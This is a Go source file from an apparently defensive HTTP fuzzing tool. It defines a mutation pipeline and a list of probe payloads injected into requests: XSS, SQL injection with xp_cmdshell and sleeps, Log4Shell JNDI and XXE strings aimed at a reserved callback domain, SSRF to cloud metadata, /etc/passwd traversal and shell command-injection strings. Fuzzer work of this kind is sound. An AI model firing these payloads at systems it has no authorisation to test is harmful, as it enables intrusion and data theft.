// Package mutate implements mutation strategies for HTTP requests including
// URI, header, JSON body, param, and sequence-level mutations.
package mutate

import (
	"math"
	"math/rand"
	"slices"
	"strings"

	"ffuuzz/internal/model"
	"ffuuzz/internal/stateful"
)

// fuzzStrings are common security-relevant payloads used by multiple mutators
// (json:string_mutation and param:string_mutation) to inject into string values.
// Each category includes grammar-breaking prefixes that close the current syntactic
// context (string, tag, attribute, expression) before injecting the payload.
var fuzzStrings = []string{
	// --- Empty / overflow ---
	"",
	strings.Repeat("A", 1024),
	strings.Repeat("A", 65536),
	"\x00\x01\x02\x03",

	// --- XSS / HTML injection ---
	// Close-tag + open-new vectors (grammar break: ">)
	`"><script>alert(1)</script>`,
	`"><img src=x onerror=alert(1)>`,
	`"><svg onload=alert(1)>`,
	// Close JS expression (grammar break: '-)
	`'-alert(1)-'`,
	// Close attribute + event handler (grammar break: ' on / " a)
	`' onmouseover=alert(1)//`,
	`" autofocus onfocus=alert(1)//`,
	// Close script block + reopen (grammar break: </)
	`</script><script>alert(1)</script>`,
	// JS pseudo-URL prefix (grammar break: javascript:)
	`javascript:alert(1)`,
	// Vanilla script tag
	"<script>alert(1)</script>",

	// --- SQL injection ---
	// Single-quote break (grammar break: ')
	"' OR '1'='1",
	"' OR 1=1--",
	"admin'--",
	"' OR SLEEP(10)--",
	"' UNION SELECT 1,2,3--",
	"' AND 1=1--",
	"' AND 1=0--",
	// Double-quote break (grammar break: ")
	`" OR 1=1--`,
	`" OR "1"="1`,
	// Close parens variants (grammar break: ) / '))
	"') OR 1=1--",
	`") OR 1=1--`,
	"')) OR 1=1--",
	`")) OR 1=1--`,
	// Numeric context (grammar break: starts with number, then boolean)
	"1 OR 1=1--",
	// Stacked queries (grammar break: ; after closing)
	"';EXEC xp_cmdshell('ping 127.0.0.1')--",
	"');WAITFOR DELAY '0:0:10'--",

	// --- LDAP / Log4Shell ---
	// Reserved names keep default probes away from third-party callback services.
	"${jndi:ldap://callback.ffuuzz.invalid/a}",
	"${jndi:rmi://callback.ffuuzz.invalid/a}",
	"${jndi:dns://callback.ffuuzz.invalid/a}",

	// --- Template injection (SSTI) ---
	"{{7*7}}",    // Jinja2/Mustache/Handlebars
	"${7*7}",     // Freemarker/Velocity/Spring EL
	"#{7*7}",     // Ruby string interpolation
	"<%= 7*7 %>", // ERB/EJS

	// --- Path traversal ---
	"../../../etc/passwd",
	"..\\..\\..\\windows\\win.ini",
	// Null-byte termination + traversal (grammar break: %00)
	"%00../../../etc/passwd",

	// --- Header injection / response splitting ---
	"\r\nX-Injected: true",
	// URL-encoded CRLF prefix (grammar break: %0d%0a)
	"%0d%0aX-Injected:%20true",

	// --- Unicode attacks ---
	"\u0000",
	"\uFFFD",
	strings.Repeat("\u202E", 100),

	// --- XXE (XML External Entity) ---
	`<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
	`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://callback.ffuuzz.invalid/xxe.dtd"> %xxe;]>`,
	`<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>`,

	// --- SSRF (Server-Side Request Forgery) ---
	"http://169.254.169.254/latest/meta-data/",
	"http://127.0.0.1:6379/",
	"http://[::1]:22/",
	"file:///etc/passwd",
	"gopher://127.0.0.1:6379/_INFO",

	// --- Command injection ---
	// Backtick substitution (grammar break: `)
	"`id`",
	// Command substitution (grammar break: $()
	"$(whoami)",
	// Newline injection (grammar break: \n / %0a)
	"\nid\n",
	"%0a id",
	// Semicolon (grammar break: ;)
	"; ls -la /",
	"; /usr/bin/id",
	// Pipe (grammar break: |)
	"| cat /etc/passwd",
	"| sleep 10",
	// Double ampersand (grammar break: &&)
	"&& id",
	"&& sleep 10",
	// Double pipe (grammar break: ||)
	"|| id",
	"|| sleep 10",
	// Close string then inject (grammar break: ' + ; or " + ;)
	"';id",
	"');id",
	`");id`,
	// Ampersand (grammar break: &)
	"& ping -c 10 127.0.0.1 &",
	// Blind sleep
	"$(sleep 10)",

	// --- Full-path command variants ---
	"/usr/bin/id",
	"%0a/usr/bin/id",
	"%0a/bin/ls -la",

	// --- Prototype pollution ---
	"__proto__",
	"constructor",
	`{"__proto__":{"isAdmin":true}}`,
	`constructor[prototype][isAdmin]=true`,
	`{"constructor":{"prototype":{"isAdmin":true}}}`, // nested JSON variant
}

// MutationResult holds the output of a mutation operation.
// Return by value; its evidence outlives scratch buffers and must never be pooled.
type MutationResult struct {
	Exchange  model.Exchange
	Operators []string // names of applied mutation operators for reproducibility
	Status    MutationStatus
	Reason    string
	Changes   []MutationChange
}

type MutationStatus string

const (
	MutationApplied         MutationStatus = "applied"
	MutationSkipped         MutationStatus = "skipped"
	MutationNoOp            MutationStatus = "no_op"
	MutationGenerationError MutationStatus = "generation_error"
)

// MutationChange is shared with the artifact model for lossless persistence.
type MutationChange = model.MutationChange

// SequenceMutationResult holds the output of a sequence mutation.
type SequenceMutationResult struct {
	Exploration         *stateful.Probe
	ExplorationSelected bool
	Sequence            *model.SequenceCriterion
	Exchanges           []model.Exchange
	Operators           []string
	Status              MutationStatus
	Reason              string
	Changes             []MutationChange
}

// ExchangeMutator mutates a single Exchange.
// Applied results include operators and exact changes; other results retain the
// input and a reason. Callers never need to complete missing mutation evidence.
type ExchangeMutator interface {
	Mutate(ex model.Exchange, rng *rand.Rand, intensity float64) MutationResult
}

// SequenceMutator mutates a sequence of Exchanges.
type SequenceMutator interface {
	Mutate(exs []model.Exchange, rng *rand.Rand, intensity float64) SequenceMutationResult
}

// ExchangeMutatorFunc adapts a function to the ExchangeMutator interface.
type ExchangeMutatorFunc func(ex model.Exchange, rng *rand.Rand, intensity float64) MutationResult

func (f ExchangeMutatorFunc) Mutate(ex model.Exchange, rng *rand.Rand, intensity float64) MutationResult {
	return f(ex, rng, intensity)
}

// PipelineResources contains prepared runtime inputs, never API-provided file paths.
type PipelineResources struct {
	Dictionary *Dictionary
}

// DefaultConfig returns sensible defaults for mutation configuration.
func DefaultConfig() model.MutationConfig {
	return model.MutationConfig{
		PathQuery:  true,
		Headers:    true,
		JSONBody:   true,
		Params:     true,
		Sequence:   true,
		Intensity:  0.5,
		MaxURLLen:  model.DefaultHTTPURLBytes,
		MaxHdrLen:  model.DefaultHTTPHeaderBytes,
		MaxBodyLen: model.DefaultHTTPBodyBytes,
	}
}

// Pipeline composes multiple ExchangeMutators into a single mutator that applies
// enabled mutation classes in sequence based on the config.
type Pipeline struct {
	xmlM       *XMLMutator
	multipartM *MultipartMutator
	graphqlM   *GraphQLMutator
	authM      *AuthMutator
	corsM      *CORSMutator
	encodingM  *EncodingMutator
	grammarM   *GrammarAwareStringMutator

	schemaM       *SchemaAwareMutator
	llmM          *LLMMutator
	cfg           model.MutationConfig
	limits        model.HTTPRequestLimits
	primitive     *PrimitiveMutator
	uri           *URIMutator
	header        *HeaderMutator
	jsonM         *JSONMutator
	param         *ParamMutator
	intensityFunc func(operatorPrefix string) float64 // optional: adaptive intensity
}

// NewPipeline uses canonical settings and separately prepared runtime resources.
func NewPipeline(cfg model.MutationConfig, resources PipelineResources) *Pipeline {
	// Every operator and the final guard receive the same resolved bounds.
	limits := cfg.RequestLimits()
	cfg.MaxURLLen, cfg.MaxHdrLen, cfg.MaxBodyLen = limits.MaxURLLen, limits.MaxHdrLen, limits.MaxBodyLen
	dict := resources.Dictionary
	if dict == nil {
		dict = NewDictionary() // campaign corpus extraction needs a dictionary
	}
	// Default selection uses the same prerequisites exposed by the public catalog.
	features := operatorFeatures{malformedHeaders: cfg.AllowMalformedHeaders, malformedJSON: cfg.AllowMalformedJSON,
		malformedMultipart: cfg.AllowMalformedMultipart, malformedEncoding: cfg.AllowMalformedEncoding, customGrammar: cfg.GrammarBNF != ""}
	ops := func(category string, configured []string) []string {
		return selectedOperators(category, configured, features)
	}
	return &Pipeline{
		xmlM:       &XMLMutator{MaxURLLen: limits.MaxURLLen, MaxHdrLen: limits.MaxHdrLen, MaxBodyLen: limits.MaxBodyLen, XXEURI: cfg.XMLXXEURI, EnabledOps: ops("xml", cfg.XML)},
		multipartM: &MultipartMutator{MaxURLLen: limits.MaxURLLen, MaxHdrLen: limits.MaxHdrLen, MaxBodyLen: limits.MaxBodyLen, AllowMalformed: cfg.AllowMalformedMultipart, EnabledOps: ops("multipart", cfg.Multipart)},
		graphqlM:   &GraphQLMutator{MaxURLLen: limits.MaxURLLen, MaxBodyLen: cfg.MaxBodyLen, MaxDepth: cfg.GraphQLMaxDepth, MaxAliases: cfg.GraphQLMaxAliases, MaxBatch: cfg.GraphQLMaxBatch, EnabledOps: ops("graphql", cfg.GraphQLOps)},
		authM:      &AuthMutator{MaxURLLen: limits.MaxURLLen, MaxBodyLen: limits.MaxBodyLen, MaxHdrLen: limits.MaxHdrLen, HMACKey: []byte(cfg.AuthHMACKey), ConfusionKey: []byte(cfg.AuthConfusionKey), EnabledOps: ops("auth", cfg.AuthOps)},
		corsM:      &CORSMutator{MaxURLLen: limits.MaxURLLen, MaxBodyLen: limits.MaxBodyLen, MaxHdrLen: limits.MaxHdrLen, EnabledOps: ops("cors", cfg.CORSOps)},
		encodingM:  &EncodingMutator{MaxHdrLen: limits.MaxHdrLen, MaxBodyLen: limits.MaxBodyLen, MaxURLLen: limits.MaxURLLen, AllowMalformed: cfg.AllowMalformedEncoding, EnabledOps: ops("encoding", cfg.EncodingOps)},
		grammarM:   prepareGrammarMutator(&GrammarAwareStringMutator{MaxBodyLen: cfg.MaxBodyLen, BNF: cfg.GrammarBNF, StartRule: cfg.GrammarStart, EnabledOps: ops("grammar", cfg.GrammarOps)}),
		// Schema hints are consumed only when SchemaAware is explicitly enabled.
		schemaM:   &SchemaAwareMutator{MaxURLLen: limits.MaxURLLen, MaxHdrLen: limits.MaxHdrLen, MaxBodyLen: limits.MaxBodyLen},
		cfg:       cfg,
		limits:    limits,
		primitive: &PrimitiveMutator{MaxURLLen: limits.MaxURLLen, MaxHdrLen: limits.MaxHdrLen, MaxBodyLen: limits.MaxBodyLen, EnabledOps: ops("primitive", cfg.Primitive)},
		uri:       &URIMutator{MaxURLLen: cfg.MaxURLLen, AllowMalformed: cfg.AllowMalformedURI, EnabledOps: ops("uri", cfg.URI)},
		header:    &HeaderMutator{MaxURLLen: limits.MaxURLLen, MaxBodyLen: limits.MaxBodyLen, MaxHdrLen: limits.MaxHdrLen, UserDict: dict, AllowMalformed: cfg.AllowMalformedHeaders, EnabledOps: ops("header", cfg.Header)},
		jsonM:     &JSONMutator{MaxBodyLen: cfg.MaxBodyLen, AllowMalformed: cfg.AllowMalformedJSON, EnabledOps: ops("json", cfg.JSON)},
		param:     &ParamMutator{MaxHdrLen: limits.MaxHdrLen, MaxURLLen: limits.MaxURLLen, MaxBodyLen: limits.MaxBodyLen, EnabledOps: ops("param", cfg.Param)},
	}
}

// All known operator names per mutator category (without the category prefix).
var (
	allURIOps       = []string{"path_segment", "query_param", "reserved_inject", "percent_encoding", "slash_manipulation", "long_value"}
	allHeaderOps    = []string{"add", "remove", "duplicate", "long_value", "dict_substitute", "conflicting"}
	allJSONOps      = []string{"type_substitute", "object_key", "array_mutation", "boundary_values", "depth_stress", "string_mutation"}
	allParamOps     = []string{"string_mutation", "add", "duplicate", "remove"}
	allPrimitiveOps = []string{"bitflip", "byteflip", "arith", "interesting", "block_op", "splice"}
	allSchemaOps    = []string{"integer_boundary", "number_boundary", "boolean_boundary", "email_injection", "string_max_boundary", "string_min_boundary", "string_injection", "enum_boundary", "type_boundary"}
)

// resolveOps returns the effective operator list for a mutator.
// nil means all operators are enabled (default behavior).
// non-nil empty means no operators are enabled (explicitly filtered to none).
func resolveOps(configured []string, all []string) []string {
	if configured == nil {
		return all
	}
	return configured
}

// Intensity returns the configured mutation intensity.
func (p *Pipeline) Intensity() float64 {
	return p.cfg.Intensity
}

// Dict returns the user dictionary, or nil if none is configured.
func (p *Pipeline) Dict() *Dictionary {
	return p.header.UserDict
}

// SetIntensityCallback configures dynamic per-operator intensity for adaptive fuzzing.
// When set, the effective probability for each operator is intensity * fn(prefix).
// When nil (default), uses static intensity.
func (p *Pipeline) SetIntensityCallback(fn func(operatorPrefix string) float64) {
	p.intensityFunc = fn
}

// SetLLMPlan installs a frozen cache before any worker uses this pipeline.
func (p *Pipeline) SetLLMPlan(plan *LLMMutator) { p.llmM = plan }

// Mutate applies enabled mutation operators to an exchange.
func (p *Pipeline) Mutate(ex model.Exchange, rng *rand.Rand, intensity float64) MutationResult {
	if rng == nil || intensity <= 0 || math.IsNaN(intensity) {
		return mutationOutcome(ex, MutationSkipped, "disabled_or_missing_rng")
	}
	if intensity > 1 {
		intensity = 1
	}
	type candidate struct {
		enabled bool
		prefix  string
		mutator ExchangeMutator
	}
	candidates := []candidate{
		{p.cfg.SchemaAware && len(ex.Request.SchemaHints) > 0, "schema", p.schemaM},
		{p.cfg.XMLBody, "xml", p.xmlM}, {p.cfg.MultipartBody, "multipart", p.multipartM},
		{p.cfg.GraphQL, "graphql", p.graphqlM}, {p.cfg.Grammar, "grammar", p.grammarM},
		{p.cfg.JSONBody, "json", p.jsonM}, {p.cfg.PathQuery, "uri", p.uri},
		{p.cfg.Headers, "header", p.header}, {p.cfg.Params, "param", p.param},
		{p.cfg.Auth, "auth", p.authM}, {p.cfg.CORS, "cors", p.corsM},
		{p.cfg.Encoding, "encoding", p.encodingM}, {p.cfg.PrimitiveBody, "primitive", p.primitive},
	}
	// Keep the disabled pipeline's RNG sequence and legacy behavior unchanged.
	if p.llmM != nil {
		candidates = append(candidates, candidate{true, "llm", p.llmM})
		// A frozen LLM plan matches the original seed, before combined URI/auth edits.
		if p.cfg.CombineMutations {
			llm := candidates[len(candidates)-1]
			copy(candidates[1:], candidates[:len(candidates)-1])
			candidates[0] = llm
		}
	}
	// A single successful operation is the default. Random order prevents one
	// applicable category from starving every category that follows it.
	if !p.cfg.CombineMutations {
		rng.Shuffle(len(candidates), func(i, j int) { candidates[i], candidates[j] = candidates[j], candidates[i] })
	}
	// Mutators own their output; reading the seed needs no speculative deep copy.
	result := ex
	var operators []string
	var changes []MutationChange
	status, reason := MutationSkipped, "no_mutation_selected"
	bodyChanged := false
	for _, c := range candidates {
		if !c.enabled {
			continue
		}
		// Structured body mutations may combine with headers/URI, but never with
		// another body rewrite which would erase evidence for the first operation.
		bodyCategory := c.prefix == "llm" || c.prefix == "schema" || c.prefix == "xml" || c.prefix == "multipart" || c.prefix == "graphql" || c.prefix == "grammar" || c.prefix == "json" || c.prefix == "param" || c.prefix == "encoding" || c.prefix == "primitive"
		if bodyChanged && bodyCategory {
			continue
		}
		multiplier := 1.0
		if p.intensityFunc != nil {
			multiplier = p.intensityFunc(c.prefix)
		}
		if math.IsNaN(multiplier) || multiplier <= 0 || rng.Float64() >= intensity*multiplier {
			continue
		}
		r := c.mutator.Mutate(result, rng, intensity)
		if r.Status != MutationApplied {
			if status != MutationGenerationError {
				status, reason = r.Status, r.Reason
			}
			continue
		}
		// Validate limits without cloning and truncating a throwaway exchange.
		if !p.withinSizeLimits(r.Exchange) {
			status, reason = MutationSkipped, "pipeline_budget_exceeded"
			continue
		}
		if r.Exchange.Request.BodyB64 != result.Request.BodyB64 {
			bodyChanged = true
		}
		result = r.Exchange
		operators = append(operators, r.Operators...)
		changes = append(changes, r.Changes...)
		if !p.cfg.CombineMutations || result.Request.HTTP1Framing != "" {
			break
		}
	}
	if len(operators) == 0 {
		return mutationOutcome(ex, status, reason)
	}
	return MutationResult{Exchange: result, Operators: operators, Changes: changes, Status: MutationApplied}
}

// Oversized candidates are rejected intact; validation never rewrites evidence.
func (p *Pipeline) withinSizeLimits(ex model.Exchange) bool {
	return mutationBudgetReason(ex, p.limits.MaxURLLen, p.limits.MaxHdrLen, p.limits.MaxBodyLen) == ""
}

// RequestLimits returns the immutable generation policy for replay wiring.
func (p *Pipeline) RequestLimits() model.HTTPRequestLimits { return p.limits }

// mapKeys keeps map traversal deterministic for seeded mutations.
func mapKeys[V any](m map[string]V) []string {
	// Mutation hot paths know the size and avoid growing an intermediate slice.
	keys := make([]string, 0, len(m))
	for key := range m {
		keys = append(keys, key)
	}
	slices.Sort(keys)
	return keys
}
